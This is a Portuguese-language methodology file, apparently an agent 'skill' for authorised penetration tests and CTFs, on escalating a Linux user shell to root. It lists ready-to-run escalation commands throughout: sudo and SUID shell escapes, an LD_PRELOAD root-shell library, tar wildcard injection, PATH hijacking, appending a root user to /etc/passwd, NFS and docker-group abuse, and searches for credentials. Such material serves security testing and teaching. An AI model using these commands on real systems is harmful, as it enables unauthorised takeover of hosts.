---
name: privesc-linux
description: >
  Avalie elevação local user→root em Linux após foothold: sudo, SUID, capabilities,
  cron, serviços, credenciais e kernel. Priorize configuração antes de exploit de
  kernel; depois use post-exploitation.
---

# Privesc Linux Skill

Metodologia de escalonamento de privilégio **local** em Linux: você já tem shell como usuário
não privilegiado e quer `uid=0`. O trabalho é **enumerar de forma disciplinada, do mais barato e
seguro para o mais arriscado**, provar cada vetor antes de abusar, e deixar o kernel exploit por
último. A regra central: **o host quase sempre entrega root por configuração errada, não por
exploit de kernel** — leia `sudo -l`, SUID, capabilities e cron antes de pensar em CVE de kernel.

Esta skill assume shell interativa estável. Se a shell for frágil (sem TTY), estabilize primeiro
(`python3 -c 'import pty; pty.spawn("/bin/bash")'`, depois `stty raw -echo; fg`) — enumerar numa
shell que morre a cada comando desperdiça tempo.

---

## Quando usar e quando não usar

**Use** quando já há shell como usuário não privilegiado em host Linux em escopo e a pergunta é a elevação local até `uid=0`.

**Não use:**

| Situação | Vai para |
|---|---|
| Host Windows | `privesc-windows` |
| Já é root e a pergunta é impacto, credenciais, lateral, persistência ou rollback | `post-exploitation` |
| Serviço em loopback ou sub-rede interna que precisa ser alcançado de fora | `pivoting-tunneling` |
| Escolher CVE de kernel ou de sudo por produto e versão, com fonte atual | `cve-watch` |
| Ainda não há shell no host | A skill que obtém o acesso (`web-exploitation`, `payload-delivery`) |
| Travou fora da elevação local, sem próximo passo | `progression` |

---

## Entrada exigida

| Entrada | Se faltar |
|---|---|
| Host em escopo e elevação local permitida em `docs/engagement-contract.md` (em CTF, o regulamento da plataforma) | Pare: preencha o contrato ou volte a `engagement-recon` |
| Shell interativa como usuário não privilegiado | Sem shell, a skill não se aplica; shell frágil, estabilize primeiro (introdução) |
| Saída de `id`, `sudo -l` e `uname -a` | Colete na seção 3 antes de escolher vetor; saídas que o operador já trouxe (SUID, `getcap`) entram como estão |
| Diretório gravável e via de transferência para as ferramentas | Fique na enumeração manual da seção 3 |
| Para kernel exploit: permissão explícita e tolerância a instabilidade do host | Não execute; registre como vetor candidato não testado |

---

## 1. Conceitos mínimos — o que concede root

Entenda o que cada vetor explora antes de procurá-lo. Root vem de um destes:

- **sudo** — o usuário pode rodar algo como root. Se for `NOPASSWD`, sem nem senha. Se o binário
  permitido escapar para shell (GTFOBins), é root direto.
- **SUID/SGID** — binário com o bit `setuid`/`setgid` roda com o **dono** do arquivo (muitas vezes
  root), não com quem o executa. Binário SUID que lê/escreve arquivo arbitrário ou escapa para
  shell = root.
- **capabilities** — fragmentos de poder de root num binário sem precisar de SUID. `cap_setuid`,
  `cap_dac_override`, `cap_dac_read_search` e afins concedem caminhos diretos para root.
- **cron / systemd timers** — tarefa que roda como root num intervalo. Se o script, seu diretório,
  ou um wildcard dentro dele for gravável por você, você injeta código que roda como root.
- **auto-load de interpretador** — processo privilegiado (cron, serviço, ou script sob `sudo`) que
  invoca um interpretador cujo **diretório de carga automática** é gravável por você. Python executa
  as linhas `import ...` de qualquer `.pth` em `site-packages`/`dist-packages` no startup; PHP que
  faz `glob`/`include` de um diretório de "plugins"; Node via `require`/`NODE_OPTIONS`. Plante o
  arquivo e ele roda com o privilégio do processo. Confira a gravabilidade:
  `python3 -c 'import site;print(site.getsitepackages())'`.
- **serviços e sockets** — processo root que você consegue influenciar: socket Unix gravável,
  D-Bus, serviço escutando em `localhost` que aceita comando.
- **kernel** — bug no kernel/driver que dá root a qualquer processo local. Poderoso, mas pode
  travar a máquina — **último recurso**.
- **PATH / wildcard** — binário privilegiado que chama um comando por nome relativo (sem caminho
  absoluto) ou expande `*`; você planta um binário/arquivo malicioso no caminho.
- **credenciais deixadas** — senha/chave de root ou de outro usuário num arquivo, histórico ou
  config. Muitas vezes o caminho mais rápido, e não é "exploit" nenhum.

A ordem de prioridade na prática: **credencial fácil → sudo → SUID/capabilities → cron/serviços →
PATH/wildcard → grupos/NFS → kernel**.

---

## 2. Ferramentas essenciais

| Ferramenta | Uso principal |
|---|---|
| `sudo -l` | Primeira coisa a rodar: o que você pode executar como root (com/sem senha) |
| `linpeas.sh` (PEASS-ng) | Enumeração automatizada completa; destaca achados por cor/severidade |
| `LinEnum.sh` (rebootuser) | Enumeração alternativa/complementar, saída mais enxuta |
| `linux-exploit-suggester.sh` (mzet-) | Mapeia versão de kernel → exploits públicos candidatos |
| `pspy` (DominicBreuker) | Observa processos e cron **sem root**, revela tarefas agendadas e seus comandos |
| `GTFOBins` (site) | Como abusar de um binário específico (sudo/SUID/capabilities) para virar root |
| `getcap -r / 2>/dev/null` | Lista binários com capabilities no sistema |
| `find / -perm -4000 -type f 2>/dev/null` | Lista binários SUID |

Notas:
- **linpeas** é o ponto de partida automatizado, mas **nunca substitui ler `sudo -l` e os achados
  de alta severidade você mesmo**. Ele aponta; você decide.
- Rode binários auxiliares a partir de diretório gravável (`/dev/shm`, `/tmp`). Transfira com o
  que existir no host: `wget`, `curl`, `scp`, ou base64 colado.
- **GTFOBins é o mapa de abuso**: achou um binário em `sudo -l`/SUID/capabilities, consulte a
  entrada dele no GTFOBins para o método exato (shell, file read, file write, suid, etc.).

> **Estado de verificação (2026-11-26).** `conferido` (opções batem com `--help`/`man`, sem execução contra alvo) em Kali Rolling: `linpeas.sh` do pacote `peass` 20261019 (`-a`), `sudo` 1.9.17p2 (`-l`), `find` 4.11.0 (`-perm`, `-exec`, `-quit`), `getcap` de libcap 2.78 (`-r`), `ss` de iproute2 7.3.0, `systemctl list-timers --all` e `busctl list` de systemd 262, `openssl passwd -1 -salt` 3.6.5, `showmount -e` de nfs-common 3.1.1, `tar` 1.35 (`--checkpoint`, `--checkpoint-action`), `docker run` 28.5.2 (`-v`, `--rm`, `-it`), `gcc` 16.2.0. `não instalado` no sistema de conferência: `pspy`, `LinEnum.sh`, `linux-exploit-suggester.sh`, `ltrace`, `strace`. `não verificado`: os métodos de abuso (escapes de sudo/SUID/capabilities, LD_PRELOAD, wildcard, PATH, `/etc/passwd`, NFS, docker/lxd) e as CVEs, que só fazem sentido no alvo. Em outro sistema ou versão, confira `--help` antes de usar.

---

## 3. Enumeração automatizada vs manual

As duas se complementam; não escolha uma só.

**Automatizada (linpeas/LinEnum)** — rápida, cobre largura, bom para não esquecer nada. Pontos
cegos: barulhenta, pode gerar ruído de detecção, e despeja tanto resultado que o achado crítico
se perde. Use para **mapear a superfície**, depois volte aos destaques manualmente.

```bash
# Baixar e rodar em memória, sem tocar o disco mais que o necessário
cd /dev/shm
curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh -o linpeas.sh
chmod +x linpeas.sh
./linpeas.sh -a | tee linpeas.out      # -a = all checks (inclui su brute e 1 min de processos)
```

**Manual** — confirma e aprofunda. Rode sempre, mesmo com linpeas disponível, no mínimo:

```bash
id; sudo -l 2>/dev/null                 # quem sou, o que posso como root
uname -a; cat /etc/os-release           # kernel e distro (para suggester)
find / -perm -4000 -type f 2>/dev/null  # SUID
find / -perm -2000 -type f 2>/dev/null  # SGID
getcap -r / 2>/dev/null                 # capabilities
cat /etc/crontab; ls -la /etc/cron.*    # cron
systemctl list-timers --all 2>/dev/null # systemd timers
ss -tlnp 2>/dev/null                     # serviços escutando (interno inclusive)
```

**pspy** fecha o buraco que a enumeração estática não vê: tarefas que rodam **enquanto você
observa**. Deixe rodando num terminal enquanto trabalha no resto:

```bash
cd /dev/shm && ./pspy64 -pf -i 1000      # imprime processos e eventos de arquivo
```

---

## 4. Vetores — detectar e abusar

Para cada vetor: **como detectar** e **como abusar por método público**. Pare no primeiro que ceder.

### 4.1 sudo

**Detectar:**
```bash
sudo -l            # lista regras; procure NOPASSWD e binários na coluna de comandos
```
Interprete a saída: `(root) NOPASSWD: /usr/bin/vim` = pode rodar `vim` como root sem senha.
`(ALL : ALL) ALL` = root direto com `sudo su`.

**Abusar:**
- **Binário explorável** — consulte o binário permitido no GTFOBins (seção *Sudo*). Muitos escapam
  para shell. Exemplos de ideia (confira a entrada exata do seu binário):
  ```bash
  sudo vim -c ':!/bin/sh'           # editores escapam para shell
  sudo find . -exec /bin/sh \; -quit
  sudo less /etc/profile            # depois !/bin/sh
  sudo env /bin/sh                  # binários que preservam/trocam env
  ```
- **NOPASSWD em script próprio** — se o script permitido for gravável, ou chamar algo gravável,
  edite-o. Se chamar binário por nome relativo, veja PATH hijacking (4.5).
- **LD_PRELOAD / LD_LIBRARY_PATH** — se `sudo -l` mostrar `env_keep+=LD_PRELOAD` (ou
  `LD_LIBRARY_PATH`), compile uma lib que roda seu código no carregamento e injete-a ao rodar um
  binário permitido:
  ```c
  // evil.c:  gcc -fPIC -shared -o /tmp/evil.so evil.c -nostartfiles
  #include <stdlib.h>
  void _init(){ setuid(0); system("/bin/sh"); }
  ```
  ```bash
  sudo LD_PRELOAD=/tmp/evil.so <binario_permitido>
  ```
- **sudo CVEs conhecidas** (mencione por nome e confira a versão com `sudo --version`): **Baron
  Samedit** (CVE-2021-3156, heap overflow), **CVE-2019-14287** (`sudo -u#-1` quando a regra usa
  `!root`), **CVE-2023-22809** (injeção de arquivo via `EDITOR`/`sudoedit`). Só considere após
  confirmar a versão vulnerável; prefira sempre a configuração errada ao exploit.

### 4.2 SUID / SGID binaries

**Detectar:**
```bash
find / -perm -4000 -type f 2>/dev/null   # SUID (roda como dono do arquivo)
find / -perm -2000 -type f 2>/dev/null   # SGID (roda com grupo do arquivo)
```
Compare a lista com o que é padrão da distro. Binários **incomuns** (um interpretador, um utilitário
de rede, um binário custom) são os alvos. `ls -la` para ver o dono (precisa ser root para privesc).

**Abusar:** consulte cada binário não-padrão no GTFOBins (seção *SUID*). Ideias gerais (confira a
entrada exata):
```bash
# Interpretadores com SUID preservam o uid efetivo se você forçar:
./python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'   # se SUID root
# Binários de leitura arbitrária → ler /etc/shadow e crackear, ou chaves SSH de root
./base64 /etc/shadow | base64 -d
# Binários de escrita arbitrária → sobrescrever /etc/passwd ou /etc/sudoers
```
Se o binário SUID for **custom**, trace o que ele executa (`strings`, `ltrace ./bin`, `strace`).
Frequentemente chama outro comando por nome relativo → PATH hijacking (4.5) ou injeção de argumento.

### 4.3 capabilities

**Detectar:**
```bash
getcap -r / 2>/dev/null
```
Procure capabilities perigosas num binário executável por você:
- `cap_setuid` → trocar para uid 0 diretamente.
- `cap_dac_override` / `cap_dac_read_search` → ignorar permissões de arquivo (ler/escrever
  `/etc/shadow`, `/etc/passwd`).
- `cap_sys_admin`, `cap_sys_ptrace` → caminhos mais indiretos.

**Abusar:** consulte o binário no GTFOBins (seção *Capabilities*). Exemplo clássico com
`cap_setuid+ep` em um interpretador:
```bash
# Se /usr/bin/python3 tem cap_setuid+ep:
/usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'
# perl com cap_setuid:
/usr/bin/perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'
```
Com `cap_dac_read_search` você lê qualquer arquivo (ex.: chave privada SSH de root) mesmo sem virar
root direto — às vezes o caminho é ler a credencial, não escalar o processo.

### 4.4 cron jobs e systemd timers

**Detectar:**
```bash
cat /etc/crontab; ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/
crontab -l 2>/dev/null
systemctl list-timers --all
# E observe o que realmente roda, com horário e comando:
./pspy64 -pf -i 1000
```
pspy é decisivo aqui: revela cron de root que não aparece nos crontabs legíveis e mostra o **comando
completo**, inclusive wildcards e caminhos relativos.

**Abusar:**
- **Script gravável** rodado por root → adicione um reverse shell ou `cp /bin/bash /tmp/rootbash;
  chmod +s /tmp/rootbash` ao script, espere o próximo tick.
- **Diretório gravável** do script → se você pode substituir o arquivo, mesmo sem poder editá-lo.
- **Wildcard injection** — cron de root roda algo como `tar czf backup.tar.gz *` num diretório
  **gravável por você**. Você cria arquivos cujos nomes viram flags do comando:
  ```bash
  # Em um diretório gravável onde root roda `tar ... *`:
  echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > exploit.sh
  touch ./--checkpoint=1
  touch ./--checkpoint-action=exec=sh\ exploit.sh
  # No próximo cron, tar executa exploit.sh como root → /tmp/rb vira shell SUID
  ```
  A mesma ideia vale para `rsync`, `chown`, `chmod` com `*` (abuso de `--reference`, etc.).
- **systemd timer** apontando para unit cujo `ExecStart` (ou o binário dele) é gravável → edite o
  alvo.

### 4.5 PATH hijacking / binários relativos

**Detectar:** binário SUID/sudo/cron que chama outro comando **sem caminho absoluto**
(`service`, `ps`, `cp`, `tar`...). Ache com `strings ./binario_suid` ou `ltrace`/`strace`.

**Abusar:** planta um binário malicioso com o nome esperado num diretório que você controla e o põe
na frente do `PATH`:
```bash
cd /tmp
echo -e '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod +s /tmp/rb' > ps   # nome do comando chamado
chmod +x ps
export PATH=/tmp:$PATH
./binario_suid_vulneravel        # roda 'ps' do seu PATH, como root
/tmp/rb -p                        # shell com euid root
```
Se for via `sudo` com `env_reset` desligado ou `secure_path` ausente, o `PATH` do usuário é
respeitado — condição necessária para o truque funcionar via sudo.

### 4.6 serviços e sockets graváveis, D-Bus

**Detectar:**
```bash
ss -tlnp 2>/dev/null                      # portas escutando (localhost = alvo interno)
ls -la /run/*.sock /var/run/*.sock 2>/dev/null
find / -type s 2>/dev/null                # sockets Unix
busctl list 2>/dev/null                   # serviços D-Bus
```
Procure: socket Unix com permissão de escrita para seu usuário/grupo; serviço root em `127.0.0.1`
(DB, Redis, API interna) que aceita comando; unit D-Bus com método privilegiado.

**Abusar:**
- **Socket Docker** (`/var/run/docker.sock`) gravável → equivale a root (ver 4.9).
- **Redis** local como root → escreve arquivo (chave SSH, cron) via `CONFIG SET dir`.
- **Serviço interno** inseguro → explore conforme a tech; muitas vezes leva a execução como root.
  Para alcançá-lo de fora, use pivoting (`pivoting-tunneling`).

### 4.7 credenciais em arquivos

Muitas vezes o caminho mais curto; não é "exploit", é leitura.

**Detectar:**
```bash
cat ~/.bash_history ~/.zsh_history 2>/dev/null
grep -RiaE 'password|passwd|secret|api[_-]?key|token' /etc /var/www /opt /home 2>/dev/null
find / -name '.env' -o -name '*.conf' -o -name 'config.php' -o -name 'wp-config.php' 2>/dev/null
cat /var/www/**/wp-config.php /var/www/**/.env 2>/dev/null
ls -la ~/.ssh /home/*/.ssh 2>/dev/null     # chaves privadas legíveis
cat /etc/passwd                            # usuários; hash inline (raro) é root fácil
ls -la /etc/passwd /etc/shadow /etc/sudoers # algum deles gravável pelo seu usuário?
```
Teste **toda** senha achada contra `su <usuário>` e `sudo` — reúso de senha é o vetor mais comum.
Chave privada SSH legível de outro usuário → `ssh -i key user@localhost`.

**`/etc/passwd` gravável** — se você pode escrever nesse arquivo, adicione um usuário root com
senha que você controla (ainda há suporte legado a hash inline no campo de senha):
```bash
openssl passwd -1 -salt x senha123                 # gera o hash
echo 'hax:$1$x$<hash_gerado>:0:0::/root:/bin/bash' >> /etc/passwd
su hax                                              # vira root
```
Com um binário SUID/capability de **escrita arbitrária**, essa é a forma mais direta de converter
"consigo escrever em qualquer arquivo" em root.

### 4.8 kernel exploits

**Quando considerar:** só depois de esgotar sudo, SUID, capabilities, cron, serviços, PATH e
credenciais. Kernel exploit é **último recurso**.

**Riscos:** exploit de kernel pode **travar (panic) a máquina**, derrubar o serviço, deixar o host
instável ou alertar monitoramento. Num CTF compartilhado ou pentest com SLA, isso é dano real.
Nunca rode como primeiro passo "no chute".

**Detectar / escolher:**
```bash
uname -a                                   # versão exata do kernel
./linux-exploit-suggester.sh               # candidatos a partir da versão
```
Confirme a versão vulnerável e prefira PoC **compilado e testado para aquela versão**. CVEs famosas
(mencionadas por nome; confira versão e distro antes): **Dirty COW** (CVE-2016-5195), **Dirty Pipe**
(CVE-2022-0847), **PwnKit** (CVE-2021-4034, pkexec/polkit), **nf_tables** (CVE-2024-1086),
**OverlayFS / GameOver(lay)** (CVE-2023-2640 / CVE-2023-32629). Compile no host alvo só se houver
toolchain; senão compile em VM idêntica e transfira o binário.

### 4.9 NFS no_root_squash, grupos docker/lxd

**NFS no_root_squash:**
```bash
cat /etc/exports; showmount -e <host> 2>/dev/null   # procure 'no_root_squash'
```
Se um export tem `no_root_squash`, um cliente **root** que montar o share cria arquivos como root
**no servidor**. Da sua máquina (onde você é root) monte o share, plante um binário SUID root nele,
e execute-o no alvo:
```bash
# na SUA máquina atacante (root):
mount -o rw,vers=3 <alvo>:/share /mnt
cp /bin/bash /mnt/rootbash; chmod +s /mnt/rootbash
# no alvo, no diretório montado:
./rootbash -p
```

**Grupo docker** (`id` mostra `docker`): montar o host e virar root:
```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh   # root no host via chroot
```

**Grupo lxd/lxc:** importar uma imagem Alpine e montar o host em um container privilegiado
(técnica pública conhecida). Monte `/` do host com `security.privileged=true` e acesse via `/mnt/root`.

Outros grupos perigosos a checar em `id`: `disk` (acesso bruto a `/dev/sda` → ler/escrever FS),
`adm` (ler logs), `video`, `shadow` (ler `/etc/shadow`).

---

## 5. Critérios de veredito

- **Privilégio obtido** — você tem `uid=0` (confirme com `id`) **estável**, e sabe **qual vetor**
  o concedeu e **por quê**. Registre o caminho reproduzível (comando a comando).
- **Caminho descartado com evidência** — não "não consegui root por SUID", e sim "a lista SUID só
  tem binários padrão da distro, nenhum no GTFOBins com método de escalonamento, confirmado X e Y".
  Um vetor só é descartado quando você detectou e testou, não quando não olhou.
- **Falso positivo** — linpeas destacou algo (ex.: binário "writable") que na prática não é gravável
  pelo seu usuário ou não é rodado por root. Confirme manualmente antes de gastar tempo.
- **Bloqueio legítimo** — todos os vetores da seção 4 foram detectados e testados, credenciais
  reusadas falharam, e nenhum kernel exploit confiável existe para a versão. Só aqui vale voltar à
  enumeração horizontal (`progression`) ou pivotar.

---

## 6. Fluxo resumido

1. Estabilize a shell e rode `id`, `sudo -l`, `uname -a`.
2. Dispare `linpeas.sh` e, em paralelo, deixe `pspy` observando.
3. Enquanto roda, confira **manualmente**: SUID, SGID, capabilities, cron, timers, `ss -tlnp`.
4. Siga a ordem de prioridade: credencial fácil → sudo → SUID/capabilities → cron/serviços →
   PATH/wildcard → grupos/NFS.
5. Para cada candidato, consulte GTFOBins para o método de abuso exato. Pare no primeiro que ceder.
6. Confirme `uid=0` com `id` e registre o caminho reproduzível.
7. Só considere kernel exploit quando tudo acima falhar, e ciente do risco de travar o host.
8. Bloqueado de verdade? Volte à enumeração horizontal / pivoting.

---

## 7. Armadilhas e erros comuns

- **Rodar kernel exploit cedo demais.** É o erro mais caro: pode derrubar a máquina e quase nunca é
  necessário. Leia `sudo -l`, SUID e capabilities **primeiro**.
- **Não ler `sudo -l` antes de tudo.** É o vetor mais rápido e mais comum; pular isso é desperdício.
- **Confiar só no linpeas.** Ele aponta muito e erra às vezes (falso positivo de "writable").
  Confirme à mão cada achado crítico antes de agir.
- **Ignorar pspy.** Cron de root frequentemente não aparece nos crontabs legíveis; sem observar os
  processos você não vê a tarefa que vira seu caminho para root.
- **Esquecer reúso de senha.** Senha achada num `.env`/history quase sempre serve para `su`/`sudo`
  de outro usuário. Teste em todos antes de assumir que é inútil.
- **Não checar os grupos de `id`.** `docker`, `lxd`, `disk`, `adm` são root (ou quase) e passam
  despercebidos se você só olha SUID.
- **Abusar de wildcard sem conferir o diretório.** O truque só funciona se o `*` é expandido num
  diretório **gravável por você** e o comando (tar/rsync/chown) aceita a flag injetada.
- **Shell instável.** Enumerar sem TTY faz você perder tempo e contexto; estabilize primeiro.
- **Não registrar o caminho.** Root sem o passo a passo reproduzível não serve para o relatório
  nem para refazer depois de uma limpeza.

---

## 8. Critério de saída

- `uid=0` confirmado com `id`, com o vetor identificado e o caminho reproduzível, comando a
  comando, no registro de evidência de `docs/engagement-contract.md`; **ou**
- todos os vetores da seção 4 detectados e testados, cada um descartado com evidência ("Bloqueio
  legítimo", seção 5).
- Nos dois casos: o que foi criado no host (cópias SUID, usuário em `/etc/passwd`, scripts e
  ferramentas enviadas, arquivos de wildcard) está listado com o comando de remoção.
- Pare antes disso quando: o host ficar instável; uma condição de parada do contrato for atingida;
  ou só restar kernel exploit sem permissão para rodá-lo (registre-o como candidato não testado e
  passe a `progression`).

---

## 9. Próxima skill

| Resultado | Vai para |
|---|---|
| Root obtido | `post-exploitation` |
| Serviço interno ou sub-rede descobertos na enumeração | `pivoting-tunneling` |
| Versão de kernel ou de sudo pede escolha de CVE com fonte atual | `cve-watch` |
| Bloqueio legítimo (seção 5) | `progression` |
| Caminho registrado, pronto para o relatório | `report-retest` |

---

## 10. Referências

- [HackTricks — Linux Privilege Escalation](https://book.hacktricks.xyz/linux-hardening/privilege-escalation)
- [GTFOBins](https://gtfobins.github.io/) — abuso de binários (sudo, SUID, capabilities)
- [PEASS-ng (linPEAS/winPEAS)](https://github.com/peass-ng/PEASS-ng)
- [g0tmi1k — Basic Linux Privilege Escalation](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [pspy — DominicBreuker](https://github.com/DominicBreuker/pspy)
- [linux-exploit-suggester — mzet-](https://github.com/mzet-/linux-exploit-suggester)
- [LinEnum — rebootuser](https://github.com/rebootuser/LinEnum)
- [PayloadsAllTheThings — Linux Privilege Escalation](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md)
- Skills correlatas: `progression`, `pivoting-tunneling`,
  `post-exploitation`, `cve-watch`.
